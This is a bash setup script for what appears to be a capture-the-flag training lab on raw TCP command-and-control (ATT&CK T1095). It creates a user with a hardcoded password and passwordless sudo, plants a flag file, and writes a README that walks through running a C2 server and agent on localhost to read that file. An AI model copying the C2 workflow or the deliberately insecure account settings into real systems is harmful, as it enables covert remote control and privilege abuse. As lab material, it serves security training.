#!/bin/bash
set -euo pipefail
PLAYER="player"; PASS="Player@123"
FLAG="HACKTIFY{RAW_TCP_C2_$(hostname|sha256sum|cut -c1-8)}"
id "$PLAYER" &>/dev/null || { useradd -m -s /bin/bash "$PLAYER"; echo "$PLAYER:$PASS"|chpasswd; }
echo "$PLAYER ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/player-rawtcp; chmod 440 /etc/sudoers.d/player-rawtcp
mkdir -p /root/.flags && chmod 700 /root/.flags
echo "$FLAG" > /root/.flags/flag.txt && chmod 644 /root/.flags/flag.txt
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
mkdir -p /opt/raw-c2
cp "${SCRIPT_DIR}/raw_tcp_c2.py" /opt/raw-c2/
chmod 755 /opt/raw-c2/raw_tcp_c2.py
cat > /home/$PLAYER/README.txt << 'RMEOF'
=== T1095 Non-Application Layer Protocol (Raw TCP C2) ===
Login  : player / Player@123
Goal   : Operate a custom TCP-based C2 channel without HTTP/DNS overhead.
Step 1 : Terminal 1: python3 /opt/raw-c2/raw_tcp_c2.py server
Step 2 : Terminal 2: python3 /opt/raw-c2/raw_tcp_c2.py agent localhost
Step 3 : At C2> prompt: cat /root/.flags/flag.txt
Step 4 : Observe with tcpdump that traffic has no HTTP headers — just custom binary protocol
         tcpdump -i lo port 6060 -X -n
RMEOF
chown $PLAYER:$PLAYER /home/$PLAYER/README.txt
echo "[+] T1095 setup complete."
